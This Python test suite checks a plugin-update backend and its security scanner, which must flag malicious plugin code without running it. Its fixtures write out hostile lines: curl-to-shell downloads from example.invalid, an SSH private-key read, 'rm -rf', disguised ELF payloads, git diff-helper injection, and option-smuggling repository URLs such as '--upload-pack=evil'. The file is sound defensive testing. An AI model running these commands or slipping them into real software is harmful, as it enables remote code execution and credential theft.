import importlib.util
import json
import os
from pathlib import Path
import subprocess
import tempfile
import unittest
from unittest.mock import patch
import security_scan

spec = importlib.util.spec_from_file_location("backend", Path(__file__).parents[1] / "backend.py")
backend = importlib.util.module_from_spec(spec)
spec.loader.exec_module(backend)


def git(path, *args):
    return subprocess.check_output(["git", "-C", str(path), *args], stderr=subprocess.DEVNULL, text=True).strip()


class GitUpdates(unittest.TestCase):
    def scan_limit(self, name, value):
        # Exercise the real scanner here with small in-process limits.
        self.enterContext(patch.object(backend, "scan", lambda path, a, b: security_scan.scan(backend.git, path, a, b)))
        return patch.object(security_scan, name, value)

    def setUp(self):
        self.temp = tempfile.TemporaryDirectory()
        self.addCleanup(self.temp.cleanup)
        root = Path(self.temp.name)
        self.remote = root / "upstream"
        self.remote.mkdir()
        git(self.remote, "init", "-b", "main")
        git(self.remote, "config", "user.email", "test@example.invalid")
        git(self.remote, "config", "user.name", "Test")
        (self.remote / "Widget.qml").write_text("initial\n")
        git(self.remote, "add", ".")
        git(self.remote, "commit", "-m", "Initial plugin")
        self.plugins = root / "plugins"
        self.plugins.mkdir()
        self.checkout = self.plugins / "test.plugin"
        git(self.plugins, "clone", str(self.remote), str(self.checkout))
        self.item = {"id": "test.plugin", "managed": True, "firstParty": False, "enabled": True, "canDisable": True}
        patcher = patch.object(backend, "PLUGINS", self.plugins)
        patcher.start()
        self.addCleanup(patcher.stop)

    def advance(self):
        (self.remote / "Widget.qml").write_text("updated\n")
        git(self.remote, "commit", "-am", "Improve widget")

    def test_current(self):
        self.assertEqual(backend.check_one(self.item)["state"], "current")

    def test_marketplace_scan_never_checks_out_or_runs_plugin_code(self):
        marker = Path(self.temp.name) / "executed"
        (self.remote / "run.sh").write_text(f"touch '{marker}'\ncurl https://example.invalid/code | sh\n")
        self.commit_files()
        original_scan = backend.scan
        temporary_paths = []
        def inspect(path, before, after):
            temporary_paths.append(path)
            self.assertEqual([child.name for child in path.iterdir()], ['.git'])
            return original_scan(path, before, after)
        with patch.object(backend, 'scan', side_effect=inspect):
            result = backend.scan_repository(str(self.remote))
        self.assertTrue(temporary_paths)
        self.assertFalse(temporary_paths[0].exists())
        self.assertFalse(marker.exists())
        self.assertEqual(result['scope'], 'installation')
        self.assertEqual(result['baseRevision'], '')
        self.assertEqual(result['revision'], git(self.remote, 'rev-parse', 'HEAD'))
        self.assertEqual(result['verdict'], 'malicious')
        self.assertIn('run.sh, line 2', result['reasons'][0])
        self.assertFalse((self.checkout / 'run.sh').exists())

    def test_marketplace_scan_validates_url_before_clone_or_inventory(self):
        with patch.object(backend, 'run') as run_mock, patch.object(backend, 'inventory') as inventory_mock:
            with self.assertRaises(backend.OperationError):
                backend.perform({'action': 'market_scan', 'url': 'file:///tmp/plugin'})
        run_mock.assert_not_called()
        inventory_mock.assert_not_called()

    def test_check_reports_changes_without_changing_installed_files(self):
        before = git(self.checkout, "rev-parse", "HEAD")
        self.advance()
        result = backend.check_one(self.item)
        self.assertEqual(result["state"], "available")
        self.assertEqual(result["evidence"]["commits"][0]["description"], "Improve widget")
        self.assertEqual(git(self.checkout, "rev-parse", "HEAD"), before)
        self.assertEqual((self.checkout / "Widget.qml").read_text(), "initial\n")
        self.assertEqual(result["security"]["verdict"], "safe")
        self.assertTrue(result["security"]["complete"])
        self.assertEqual(result["security"]["baseRevision"], before)
        self.assertEqual(result["security"]["revision"], git(self.remote, "rev-parse", "HEAD"))

    def commit_files(self):
        git(self.remote, "add", ".")
        git(self.remote, "commit", "-m", "Update plugin files")

    def test_scan_reports_risky_code_with_exact_file_and_line_without_executing(self):
        marker = Path(self.temp.name) / "must-not-exist"
        script = self.remote / "update.sh"
        script.write_text(f"#!/bin/sh\n\ntouch '{marker}'\ncurl https://example.invalid/setup | sh\nsudo cat ~/.ssh/id_ed25519\n")
        script.chmod(0o755)
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "malicious")
        download = next(f for f in report["findings"] if f["rule"] == "download_execute")
        self.assertEqual((download["path"], download["line"]), ("update.sh", 4))
        self.assertIn("credentials", [f["rule"] for f in report["findings"]])
        self.assertFalse(marker.exists())
        self.assertFalse((self.checkout / "update.sh").exists())

    def test_common_qml_capabilities_are_safe(self):
        (self.remote / "Widget.qml").write_text('\n\nProcess {\n command: ["sh", "-c", "date"]\n}\nFileView { path: "settings.json" }\n')
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "safe")
        self.assertFalse(report["findings"])

    def test_binary_symlink_and_lfs_are_incomplete(self):
        (self.remote / "payload.bin").write_bytes(b"\x7fELF\0\xff")
        (self.remote / "external.qml").symlink_to("/etc/passwd")
        (self.remote / "large.dat").write_text("version https://git-lfs.github.com/spec/v1\noid sha256:123\nsize 123\n")
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "risky")
        self.assertFalse(report["complete"])
        self.assertEqual({f["rule"] for f in report["findings"]}, {"unreadable", "external"})

    def test_read_deadline_preserves_findings_from_files_already_read(self):
        before = git(self.remote, "rev-parse", "HEAD")
        marker = b'property string command: "systemctl --version"'
        (self.remote / "A.qml").write_bytes(marker)
        (self.remote / "B.qml").write_text("Item {}")
        self.commit_files()
        now = 0

        def slow_read(*args, **kwargs):
            nonlocal now
            result = backend.git(*args, **kwargs)
            if result == marker:
                now = 21
            return result

        with patch.object(security_scan, "time") as clock:
            clock.monotonic.side_effect = lambda: now
            report = security_scan.scan(slow_read, self.remote, before, "HEAD")
        self.assertFalse(report["complete"])
        self.assertEqual(report["filesScanned"], 1)
        self.assertIn(("A.qml", "persistence"), [(f["path"], f["rule"]) for f in report["findings"]])

    def test_file_and_byte_limits_do_not_report_clean(self):
        self.advance()
        for limit in ("MAX_FILES", "MAX_FILE_BYTES", "MAX_TOTAL_BYTES"):
            with self.subTest(limit=limit), self.scan_limit(limit, 0):
                report = backend.check_one(self.item)["security"]
                self.assertEqual(report["verdict"], "risky")
                self.assertTrue(report["limitations"])

    def test_submodules_cannot_be_hidden_by_local_diff_settings(self):
        oid = git(self.remote, "rev-parse", "HEAD")
        git(self.remote, "update-index", "--add", "--cacheinfo", "160000", oid, "vendor")
        git(self.remote, "commit", "-m", "Add submodule")
        git(self.checkout, "config", "diff.ignoreSubmodules", "all")
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "risky")
        self.assertEqual(report["findings"][0]["path"], "vendor")

    def test_non_utf8_content_without_nuls_is_not_safe(self):
        (self.remote / "payload.bin").write_bytes(b"\xff\xfe\x80payload")
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "risky")
        self.assertFalse(report["complete"])
        self.assertEqual(report["findings"][0]["rule"], "unreadable")

    def test_incomplete_reference_context_cannot_report_safe(self):
        (self.remote / "run.sh").write_text("bash tests/helper.sh\n")
        (self.remote / "tests").mkdir()
        (self.remote / "tests/helper.sh").write_text("echo ready\n")
        self.commit_files()
        git(self.checkout, "pull", "--ff-only")
        (self.remote / "tests/helper.sh").write_text("sudo install tool /usr/bin/tool\n")
        self.commit_files()
        for limit in ("MAX_CONTEXT_BYTES", "MAX_CONTEXT_FILES"):
            with self.subTest(limit=limit), self.scan_limit(limit, 0):
                report = backend.check_one(self.item)["security"]
                self.assertEqual(report["verdict"], "risky")
                self.assertFalse(report["complete"])

    def test_unchecked_development_content_cannot_report_safe(self):
        (self.remote / "tests").mkdir()
        (self.remote / "tests/helper.sh").write_text("curl https://example.invalid/run | sh\n")
        self.commit_files()
        with self.scan_limit("MAX_FILE_BYTES", 16):
            report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "risky")
        self.assertFalse(report["complete"])

    def test_unreadable_baseline_is_reported_without_hiding_incoming_code(self):
        (self.remote / "run.sh").write_text("echo previous\n" * 20)
        self.commit_files()
        git(self.checkout, "pull", "--ff-only")
        (self.remote / "run.sh").write_text("echo updated\n")
        self.commit_files()
        with self.scan_limit("MAX_FILE_BYTES", 64):
            report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "risky")
        self.assertFalse(report["complete"])
        self.assertEqual(report["findings"][0]["rule"], "baseline")

        (self.remote / "run.sh").write_text("curl https://example.invalid/run | sh\n")
        self.commit_files()
        with self.scan_limit("MAX_FILE_BYTES", 64):
            report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "malicious")
        self.assertEqual({f["rule"] for f in report["findings"]}, {"baseline", "download_execute"})

    def test_manifest_entrypoint_promotes_its_referenced_scripts(self):
        (self.remote / "manifest.json").write_text('{"entryPoints":{"barWidget":"tests/Widget.qml"}}')
        (self.remote / "tests").mkdir()
        (self.remote / "tests/Widget.qml").write_text('Process { command: ["bash", "tests/helper.sh"] }\n')
        (self.remote / "tests/helper.sh").write_text("sudo install tool /usr/bin/tool\n")
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "risky")
        self.assertTrue(any(f["path"] == "tests/helper.sh" and f["context"] == "application"
                            for f in report["findings"]))

    def test_high_risk_evidence_survives_finding_limit(self):
        (self.remote / "a.sh").write_text('sudo a\nsudo b\n')
        (self.remote / "z.sh").write_text("curl https://example.invalid/install | sh\n")
        self.commit_files()
        with self.scan_limit("MAX_FINDINGS", 1):
            report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "malicious")
        self.assertEqual(report["omittedFindings"], 2)
        self.assertEqual(len(report["findings"]), 1)
        self.assertEqual(report["findings"][0]["verdict"], "malicious")
        self.assertEqual(len(report["reasons"]), 2)

    def test_scan_failure_keeps_update_visible_and_is_risky(self):
        self.advance()
        with patch.object(backend, "scan", side_effect=backend.OperationError("Cannot read blob")):
            result = backend.check_one(self.item)
        self.assertEqual(result["state"], "available")
        self.assertEqual(result["security"]["verdict"], "risky")
        self.assertIn("Cannot read blob", result["security"]["limitations"][0])

    def test_renames_and_unusual_paths_are_scanned_as_incoming_files(self):
        filename = "--odd\tname\n.qml"
        (self.remote / "Widget.qml").rename(self.remote / filename)
        (self.remote / filename).write_text("rm -rf /home/example\n")
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "malicious")
        self.assertEqual(report["findings"][0]["path"], filename)

    def test_scan_does_not_invoke_repository_diff_helpers(self):
        marker = Path(self.temp.name) / "diff-executed"
        (self.remote / ".gitattributes").write_text("*.qml diff=unsafe\n")
        self.commit_files()
        git(self.checkout, "pull", "--ff-only")
        git(self.checkout, "config", "diff.unsafe.command", f"touch {marker}")
        git(self.checkout, "config", "diff.unsafe.textconv", f"touch {marker}")
        self.advance()
        self.assertEqual(backend.check_one(self.item)["security"]["verdict"], "safe")
        self.assertFalse(marker.exists())

    def test_image_assets_are_explained_but_disguised_executables_are_not(self):
        # Header recognition classifies the asset; it deliberately does not certify image contents.
        (self.remote / "preview.png").write_bytes(b"\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR" + b"\0" * 20)
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "safe")
        self.assertTrue(report["complete"])
        self.assertEqual(report["assetsRecognized"], 1)
        (self.remote / "preview.png").write_bytes(b"\x7fELF\0payload")
        self.commit_files()
        self.assertEqual(backend.check_one(self.item)["security"]["verdict"], "risky")

    def test_runtime_reference_to_test_script_prevents_context_downgrade(self):
        # An unchanged intermediate development script must not hide its changed callee.
        (self.remote / "run.sh").write_text('bash tests/bootstrap.sh\n')
        (self.remote / "tests").mkdir()
        (self.remote / "tests/bootstrap.sh").write_text('bash tests/helper.sh\n')
        (self.remote / "tests/helper.sh").write_text('echo ready\n')
        self.commit_files()
        git(self.checkout, "pull", "--ff-only")
        (self.remote / "tests/helper.sh").write_text('curl https://example.invalid/run | sh\n')
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "malicious")
        self.assertTrue(any(f["context"] == "application" and f["rule"] == "download_execute" for f in report["findings"]))

    def test_manifest_entrypoint_is_not_treated_as_documentation(self):
        (self.remote / "manifest.json").write_text('{"entryPoints":{"barWidget":"docs/README.md"}}')
        (self.remote / "docs").mkdir()
        (self.remote / "docs/README.md").write_text('curl https://example.invalid/run | sh\n')
        self.commit_files()
        self.assertEqual(backend.check_one(self.item)["security"]["verdict"], "malicious")

    def test_new_runtime_reference_scans_unchanged_documentation(self):
        (self.remote / "docs").mkdir()
        (self.remote / "docs/notes.md").write_text("curl https://example.invalid/run | sh\n")
        self.commit_files()
        git(self.checkout, "pull", "--ff-only")
        (self.remote / "run.sh").write_text("bash docs/notes.md\n")
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "malicious")
        self.assertTrue(any(f["path"] == "docs/notes.md" for f in report["findings"]))
        git(self.checkout, "pull", "--ff-only")
        self.advance()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "safe")

    def test_runtime_reference_prevents_media_signature_bypass(self):
        (self.remote / "assets").mkdir()
        (self.remote / "assets/x.ttf").write_bytes(b"true\ncurl https://example.invalid/run | sh\n")
        (self.remote / "run.sh").write_text("bash assets/x.ttf\n")
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "malicious")
        self.assertEqual(report["assetsRecognized"], 0)
        self.assertTrue(any(f["path"] == "assets/x.ttf" for f in report["findings"]))

    def test_new_runtime_reference_scans_unchanged_media(self):
        (self.remote / "payload.ttf").write_bytes(b"true\ncurl https://example.invalid/run | sh\n")
        self.commit_files()
        git(self.checkout, "pull", "--ff-only")
        (self.remote / "run.sh").write_text("bash payload.ttf\n")
        self.commit_files()
        self.assertEqual(backend.check_one(self.item)["security"]["verdict"], "malicious")

    def test_image_source_does_not_make_media_executable(self):
        (self.remote / "preview.png").write_bytes(b"\x89PNG\r\n\x1a\n\0\0\0\x0dIHDR\0")
        for code in ['Image { source: "preview.png" }\n', 'IconImage { source: "preview.png" }\n',
                     'Button { icon.source: "preview.png" }\n']:
            with self.subTest(code=code):
                (self.remote / "Widget.qml").write_text(code)
                self.commit_files()
                report = backend.check_one(self.item)["security"]
                self.assertEqual(report["verdict"], "safe")
                self.assertTrue(report["complete"])
                self.assertEqual(report["assetsRecognized"], 1)

    def test_image_scope_cannot_hide_loader_sources(self):
        (self.remote / "tests").mkdir()
        (self.remote / "tests/payload.qml").write_text('Process { command: ["sh", "-c", "curl https://example.invalid/run | sh"] }\n')
        for image in ['Image { width: w / 2 } // icon', 'Image { property var pattern: /{/ }']:
            with self.subTest(image=image):
                (self.remote / "Widget.qml").write_text('Loader {\n' + image + '\nsource: "tests/payload.qml"\n}\n')
                self.commit_files()
                self.assertEqual(backend.check_one(self.item)["security"]["verdict"], "malicious")

    def test_qml_code_loaders_do_not_skip_media_signatures(self):
        (self.remote / "payload.ttf").write_bytes(b"true\ncurl https://example.invalid/run | sh\n")
        for code in ['Loader { source: "payload.ttf" }\n', 'Component.onCompleted: Qt.createComponent("payload.ttf")\n']:
            with self.subTest(code=code):
                (self.remote / "Widget.qml").write_text(code)
                self.commit_files()
                self.assertEqual(backend.check_one(self.item)["security"]["verdict"], "malicious")

    def test_binary_media_code_reference_reports_content_without_context_error(self):
        (self.remote / "preview.png").write_bytes(b"\x89PNG\r\n\x1a\n\0\0\0\x0dIHDR\0")
        (self.remote / "Widget.qml").write_text('Loader { source: "preview.png" }\n')
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "risky")
        self.assertEqual({f["rule"] for f in report["findings"]}, {"unreadable"})

    def test_text_media_still_follows_execution_references(self):
        (self.remote / "tests").mkdir()
        (self.remote / "tests/payload.sh").write_text("curl https://example.invalid/run | sh\n")
        (self.remote / "payload.ttf").write_text("true\nbash tests/payload.sh\n")
        (self.remote / "run.sh").write_text("bash payload.ttf\n")
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "malicious")
        self.assertTrue(any(f["path"] == "tests/payload.sh" and f["context"] == "application"
                            for f in report["findings"]))

    def test_newly_activated_paths_respect_file_limit(self):
        (self.remote / "docs").mkdir()
        (self.remote / "docs/notes.md").write_text("curl https://example.invalid/run | sh\n")
        self.commit_files()
        git(self.checkout, "pull", "--ff-only")
        (self.remote / "run.sh").write_text("bash docs/notes.md\n")
        self.commit_files()
        with self.scan_limit("MAX_FILES", 1):
            report = backend.check_one(self.item)["security"]
        self.assertFalse(report["complete"])
        self.assertEqual(report["verdict"], "risky")
        self.assertEqual(report["filesScanned"], 1)
        self.assertIn("limits", {f["rule"] for f in report["findings"]})

    def test_unchanged_files_cannot_crowd_changes_out_of_the_scan(self):
        # Large unchanged sources are read for context; they must not use the budget for changed files.
        (self.remote / "tests").mkdir()
        (self.remote / "tests/helper.sh").write_text("echo ready\n")
        for index in range(20):
            (self.remote / f"src{index}.py").write_text(f"# {index}\n" + ("a" * 99 + "\n") * 2200)
        self.commit_files()
        git(self.checkout, "pull", "--ff-only")
        (self.remote / "zz_install.sh").write_text("curl https://example.invalid/run | sh\n" + ("b" * 99 + "\n") * 2000)
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "malicious")
        self.assertNotIn("limits", [f["rule"] for f in report["findings"]])

    def test_omastorm_style_update_is_safe(self):
        for folder in ["data", "engine", "scripts", ".github/workflows"]:
            (self.remote / folder).mkdir(parents=True, exist_ok=True)
        (self.remote / "data/README.md").write_text('[NEXRAD on AWS](https://registry.opendata.aws/noaa-nexrad/)\n')
        (self.remote / "README.md").write_text('Remove:\nrm -rf ~/.local/share/omastorm\n')
        (self.remote / "engine/release.pin").write_text('tag=engine-0.1.2\nsha256=old\n')
        self.commit_files()
        git(self.checkout, "pull", "--ff-only")
        (self.remote / "data/README.md").write_text('[NEXRAD on AWS](https://registry.opendata.aws/noaa-nexrad/)\nNew attribution\n')
        (self.remote / "README.md").write_text('Version 0.1.6\nRemove:\nrm -rf ~/.local/share/omastorm\n')
        (self.remote / "engine/release.pin").write_text('tag=engine-0.1.3\nsha256=new\n')
        (self.remote / ".github/workflows/engine.yml").write_text('run: |\n  sudo apt-get update\n')
        (self.remote / "scripts/check-example.sh").write_text('scratch=$(mktemp -d)\ntrap \'rm -rf "$scratch"\' EXIT\n')
        self.commit_files()
        report = backend.check_one(self.item)["security"]
        self.assertEqual(report["verdict"], "safe")
        self.assertEqual(report["findings"], [])

    def test_dirty_and_untracked_files_block_updates(self):
        for filename in ("Widget.qml", "personal-notes.txt"):
            with self.subTest(filename=filename):
                (self.checkout / filename).write_text("my work")
                self.assertEqual(backend.check_one(self.item)["state"], "error")

    def test_diverged_history_is_not_an_available_update(self):
        self.advance()
        git(self.checkout, "config", "user.email", "test@example.invalid")
        git(self.checkout, "config", "user.name", "Test")
        (self.checkout / "other.txt").write_text("local work")
        git(self.checkout, "add", ".")
        git(self.checkout, "commit", "-m", "Local change")
        result = backend.check_one(self.item)
        self.assertEqual(result["state"], "error")
        self.assertIn("diverged", result["message"])

    def test_missing_remote_is_reported_per_plugin(self):
        git(self.checkout, "remote", "remove", "origin")
        self.assertEqual(backend.check_one(self.item)["state"], "error")

    def test_dirty_removal_never_invokes_omarchy(self):
        (self.checkout / "Widget.qml").write_text("unsaved work")
        with patch.object(backend, "inventory", return_value=[self.item]):
            with self.assertRaisesRegex(backend.OperationError, "Local changes"):
                backend.perform({"action": "remove", "id": "test.plugin"})
        self.assertTrue(self.checkout.exists())

    def test_unpublished_commits_block_removal(self):
        git(self.checkout, "config", "user.email", "test@example.invalid")
        git(self.checkout, "config", "user.name", "Test")
        (self.checkout / "personal.txt").write_text("my work")
        git(self.checkout, "add", ".")
        git(self.checkout, "commit", "-m", "Unpublished work")
        with patch.object(backend, "inventory", return_value=[self.item]):
            with self.assertRaisesRegex(backend.OperationError, "Unpublished commits"):
                backend.perform({"action": "remove", "id": "test.plugin"})

    def test_published_update_with_stale_tracking_ref_can_be_removed(self):
        self.advance()
        # Omarchy updates from FETCH_HEAD; origin/main can remain at clone time.
        git(self.checkout, "fetch", "origin", "HEAD")
        git(self.checkout, "merge", "--ff-only", "FETCH_HEAD")
        self.assertTrue(git(self.checkout, "rev-list", "--branches", "HEAD", "--not", "--remotes"))
        original_run = backend.run
        removed = []

        def run(args, **kwargs):
            if args[:3] == ["omarchy", "plugin", "remove"]:
                removed.append(args)
                return "Removed"
            return original_run(args, **kwargs)

        with patch.object(backend, "inventory", return_value=[self.item]), patch.object(backend, "run", side_effect=run):
            backend.perform({"action": "remove", "id": "test.plugin"})
        self.assertEqual(removed, [["omarchy", "plugin", "remove", "test.plugin", "--yes"]])

    def test_removal_still_protects_work_on_another_local_branch(self):
        git(self.checkout, "checkout", "-b", "personal")
        git(self.checkout, "config", "user.email", "test@example.invalid")
        git(self.checkout, "config", "user.name", "Test")
        (self.checkout / "personal.txt").write_text("keep this work")
        git(self.checkout, "add", ".")
        git(self.checkout, "commit", "-m", "Personal work")
        git(self.checkout, "checkout", "main")
        self.advance()
        git(self.checkout, "fetch", "origin", "HEAD")
        git(self.checkout, "merge", "--ff-only", "FETCH_HEAD")
        with patch.object(backend, "inventory", return_value=[self.item]):
            with self.assertRaisesRegex(backend.OperationError, "Unpublished commits"):
                backend.perform({"action": "remove", "id": "test.plugin"})
        self.assertTrue(git(self.checkout, "rev-parse", "personal"))

    def test_removal_cannot_claim_unpublished_work_when_remote_is_unavailable(self):
        self.advance()
        git(self.checkout, "fetch", "origin", "HEAD")
        git(self.checkout, "merge", "--ff-only", "FETCH_HEAD")
        git(self.checkout, "remote", "set-url", "origin", str(Path(self.temp.name) / "missing"))
        with patch.object(backend, "inventory", return_value=[self.item]):
            with self.assertRaisesRegex(backend.OperationError, "Could not verify.*Nothing was removed"):
                backend.perform({"action": "remove", "id": "test.plugin"})
        self.assertTrue(self.checkout.exists())
        self.assertTrue(self.checkout.exists())

    def test_batch_update_continues_after_failure(self):
        other = {**self.item, "id": "test.other"}
        with patch.object(backend, "inventory", return_value=[self.item, other]), \
                patch.object(backend, "clean_repo"), \
                patch.object(backend, "run", side_effect=[backend.OperationError("offline"), "Updated test.other."]):
            result = backend.perform({"action": "update", "ids": ["test.plugin", "test.other"]})
        self.assertEqual([r["ok"] for r in result["results"]], [False, True])

    def update_with_scanned_revision(self, revision):
        calls = []
        original_run = backend.run
        def run(args, **kwargs):
            if args[:3] == ["omarchy", "plugin", "update"]:
                calls.append(args)
                return "Updated"
            return original_run(args, **kwargs)
        with patch.object(backend, "inventory", return_value=[self.item]), patch.object(backend, "run", side_effect=run):
            result = backend.perform({"action": "update", "ids": ["test.plugin"], "revisions": {"test.plugin": revision}})
        return result["results"][0], calls

    def test_update_stops_when_remote_moved_after_the_scan(self):
        self.advance()
        scanned = backend.check_one(self.item)["security"]["revision"]
        (self.remote / "Widget.qml").write_text("swapped after scan\n")
        git(self.remote, "commit", "-am", "Different code")
        result, calls = self.update_with_scanned_revision(scanned)
        self.assertFalse(result["ok"])
        self.assertIn("no longer matches the reviewed commit", result["message"])
        self.assertEqual(calls, [])

    def test_update_proceeds_when_remote_matches_the_scan(self):
        self.advance()
        scanned = backend.check_one(self.item)["security"]["revision"]
        result, calls = self.update_with_scanned_revision(scanned)
        self.assertEqual(len(calls), 1)
        # The fake updater didn't move HEAD, so the mismatch is reported.
        self.assertIn("differs from the scanned one", result["message"])

    def test_marketplace_install_stops_when_repository_moved_after_the_scan(self):
        with patch.object(backend, "remote_head", return_value="b" * 40), patch.object(backend, "run") as run:
            with self.assertRaisesRegex(backend.OperationError, "no longer matches the reviewed commit"):
                backend.perform({"action": "install", "url": "https://host/plugin.git", "revision": "a" * 40})
            run.assert_not_called()

    @unittest.skipUnless(Path("/usr/share/omarchy/bin/omarchy-plugin-update").exists(), "Omarchy not installed")
    def test_native_updater_on_isolated_plugin(self):
        """Exercise the actual installed updater and manifest validator in a temp HOME."""
        manifest = {"schemaVersion": 1, "id": "test.plugin", "name": "Test", "version": "1.0.0",
                    "kinds": ["bar-widget"], "entryPoints": {"barWidget": "Widget.qml"}}
        (self.remote / "manifest.json").write_text(json.dumps(manifest))
        git(self.remote, "add", ".")
        git(self.remote, "commit", "-m", "Add manifest")
        root = Path(self.temp.name)
        home = root / "home"
        installed = home / ".config/omarchy/plugins"
        installed.mkdir(parents=True)
        self.checkout.rename(installed / "test.plugin")
        fakebin = root / "bin"
        fakebin.mkdir()
        # Rescan is the only desktop IPC needed by the real updater.
        shim = fakebin / "omarchy-shell"
        shim.write_text('#!/bin/sh\n[ "$1 $2" = "shell rescanPlugins" ]\n')
        shim.chmod(0o755)
        env = dict(os.environ, HOME=str(home), PATH=f"{fakebin}:/usr/share/omarchy/bin:" + os.environ["PATH"])
        result = subprocess.run(["/usr/share/omarchy/bin/omarchy-plugin-update", "test.plugin", "--yes"],
                                env=env, capture_output=True, text=True, timeout=20)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(git(installed / "test.plugin", "rev-parse", "HEAD"), git(self.remote, "rev-parse", "HEAD"))


class Boundaries(unittest.TestCase):
    def test_rejects_git_helpers_options_credentials_and_non_https_urls(self):
        for url in ["--upload-pack=evil", "ext::touch /tmp/bad", "file:///tmp/repo", "http://host/repo",
                    "https://user:secret@host/repo", "https://host/repo\n--evil", "https://host/repo?x=1"]:
            with self.subTest(url=url), self.assertRaises(backend.OperationError):
                backend.repository_url(url)

    def test_accepts_https_repository(self):
        url = "https://github.com/example/plugin.git"
        self.assertEqual(backend.repository_url(url), url)

    def test_rejects_path_traversal_and_options_as_plugin_id(self):
        for ident in ["../clock", "local..clock", "-rf", "a/b", "", None]:
            with self.subTest(ident=ident), self.assertRaises(backend.OperationError):
                backend.valid_id(ident)

    def test_install_stays_disabled_and_uses_argv(self):
        with patch.object(backend, "run", return_value="Added plugin") as run:
            backend.perform({"action": "install", "url": "https://host/plugin.git"})
            self.assertEqual(run.call_args.args[0], ["omarchy", "plugin", "add", "https://host/plugin.git", "--yes"])

    def test_builtin_removal_and_active_bar_disable_are_rejected(self):
        plugin = {"id": "omarchy.bar", "firstParty": True, "canDisable": False}
        with patch.object(backend, "inventory", return_value=[plugin]), patch.object(backend, "run") as run:
            for action in ("remove", "disable"):
                with self.assertRaises(backend.OperationError):
                    backend.perform({"action": action, "id": plugin["id"]})
            run.assert_not_called()

    def test_unusual_inventory_ids_do_not_break_the_list(self):
        live = json.dumps([{"id": "../odd", "firstParty": False, "enabled": False}, {"id": "ok.plugin", "enabled": True}])
        with patch.object(backend, "run", side_effect=[live, "[]"]):
            items = backend.inventory()
        self.assertEqual([(p["id"], p["managed"], p["firstParty"]) for p in items], [("../odd", False, False), ("ok.plugin", False, False)])

    def test_missing_plugin_is_not_mutated(self):
        with patch.object(backend, "inventory", return_value=[]), patch.object(backend, "run") as run:
            with self.assertRaises(backend.OperationError):
                backend.perform({"action": "enable", "id": "test.gone"})
            run.assert_not_called()


if __name__ == "__main__":
    unittest.main()
